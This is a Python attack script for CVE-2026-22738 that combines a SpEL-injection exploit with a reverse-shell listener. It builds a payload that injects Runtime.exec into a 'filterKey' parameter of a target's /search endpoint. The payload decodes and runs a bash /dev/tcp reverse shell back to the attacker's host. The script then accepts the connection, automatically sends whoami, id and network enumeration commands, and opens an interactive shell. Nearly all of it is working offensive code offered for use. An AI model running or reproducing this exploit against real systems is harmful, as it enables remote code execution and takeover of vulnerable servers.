#!/usr/bin/env python3
"""
CVE-2026-22738 — Python reverse shell handler for macOS
Usage:
    python3 listener.py [--lhost 192.168.128.8] [--lport 4444]
    python3 listener.py --exploit --target http://<TARGET>:8080 --lhost 192.168.128.8

Modes:
    listener only   — wait for incoming shell, then go interactive
    --exploit mode  — fire the SpEL payload AND listen (all-in-one)
"""

import argparse
import socket
import sys
import threading
import select
import os

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False


# ---------------------------------------------------------------------------
# Payload helpers (same logic as exploit.py)
# ---------------------------------------------------------------------------

def spel_filter_key(cmd: str) -> str:
    return (
        f'''"'] + T(java.lang.Runtime).getRuntime().exec('''
        f'''new String[]{{'/bin/bash','-c','{cmd}'}}) + #metadata['"'''
    )


def build_revshell_payload(lhost: str, lport: int) -> str:
    """Base64-encode the bash reverse shell to avoid single-quote issues."""
    import base64
    bash_cmd = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"
    b64 = base64.b64encode(bash_cmd.encode()).decode()
    cmd = f"echo {b64}|base64 -d|bash"
    return spel_filter_key(cmd)


def fire_exploit(target: str, lhost: str, lport: int) -> None:
    if not HAS_REQUESTS:
        print("[!] requests not installed — run: pip install requests")
        sys.exit(1)
    payload = build_revshell_payload(lhost, lport)
    print(f"[*] Firing SpEL reverse shell → {lhost}:{lport}")
    try:
        r = requests.get(
            f"{target}/search",
            params={"filterKey": payload, "filterValue": "x", "query": "hello"},
            timeout=10,
        )
        print(f"[*] HTTP {r.status_code} (EL1030E={'EL1030E' in r.text})")
    except Exception as e:
        print(f"[!] Request failed: {e}")


# ---------------------------------------------------------------------------
# Listener
# ---------------------------------------------------------------------------

def interactive_shell(conn: socket.socket) -> None:
    """
    Simple interactive loop: forward stdin → socket, socket → stdout.
    Works without a PTY — no job control, but fully usable.
    """
    conn.setblocking(False)

    import termios, tty
    old_settings = None
    try:
        old_settings = termios.tcgetattr(sys.stdin.fileno())
        tty.setraw(sys.stdin.fileno())
    except Exception:
        pass  # not a real tty (e.g. piped input)

    try:
        while True:
            rlist, _, _ = select.select([conn, sys.stdin], [], [], 0.1)
            for src in rlist:
                if src is conn:
                    data = b""
                    try:
                        data = conn.recv(4096)
                    except BlockingIOError:
                        pass
                    if not data:
                        print("\r\n[*] Connection closed by remote.")
                        return
                    sys.stdout.buffer.write(data)
                    sys.stdout.buffer.flush()
                elif src is sys.stdin:
                    data = os.read(sys.stdin.fileno(), 1)
                    if not data:
                        return
                    conn.sendall(data)
    except KeyboardInterrupt:
        print("\r\n[*] Interrupted.")
    finally:
        if old_settings:
            try:
                termios.tcsetattr(sys.stdin.fileno(), termios.TCSADRAIN, old_settings)
            except Exception:
                pass


def start_listener(lhost: str, lport: int) -> socket.socket:
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((lhost, lport))
    srv.listen(1)
    print(f"[*] Listening on {lhost}:{lport} ...")
    return srv


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-22738 Python reverse shell listener"
    )
    parser.add_argument("--lhost", default="0.0.0.0",
        help="IP to listen on (default: 0.0.0.0 — use your VPN IP to restrict)")
    parser.add_argument("--lport", type=int, default=4444,
        help="Port to listen on (default: 4444)")
    parser.add_argument("--exploit", action="store_true",
        help="Also fire the SpEL exploit payload (requires --target)")
    parser.add_argument("--target", default=None,
        help="Vulnerable app base URL, e.g. http://10.80.x.x:8080")
    args = parser.parse_args()

    if args.exploit and not args.target:
        parser.error("--exploit requires --target")

    srv = start_listener(args.lhost, args.lport)

    if args.exploit:
        # Fire the payload in a background thread so listener is already up
        lhost_for_payload = args.lhost if args.lhost != "0.0.0.0" else "192.168.128.8"
        t = threading.Thread(
            target=fire_exploit,
            args=(args.target.rstrip("/"), lhost_for_payload, args.lport),
            daemon=True,
        )
        t.start()

    print("[*] Waiting for connection ...")
    srv.settimeout(120)
    try:
        conn, addr = srv.accept()
    except socket.timeout:
        print("[!] Timed out waiting for connection.")
        sys.exit(1)
    finally:
        srv.close()

    print(f"[+] Shell from {addr[0]}:{addr[1]}")

    # Auto-enumerate: run whoami and ip a s immediately on connect
    import time
    time.sleep(0.5)
    for auto_cmd in ["whoami", "id", "hostname -I || ifconfig 2>/dev/null || ip a s 2>/dev/null"]:
        conn.sendall((auto_cmd + "\n").encode())
        time.sleep(0.8)

    print("[*] Auto-enum sent. Type commands. Ctrl+C to exit.\n")

    interactive_shell(conn)
    conn.close()


if __name__ == "__main__":
    main()
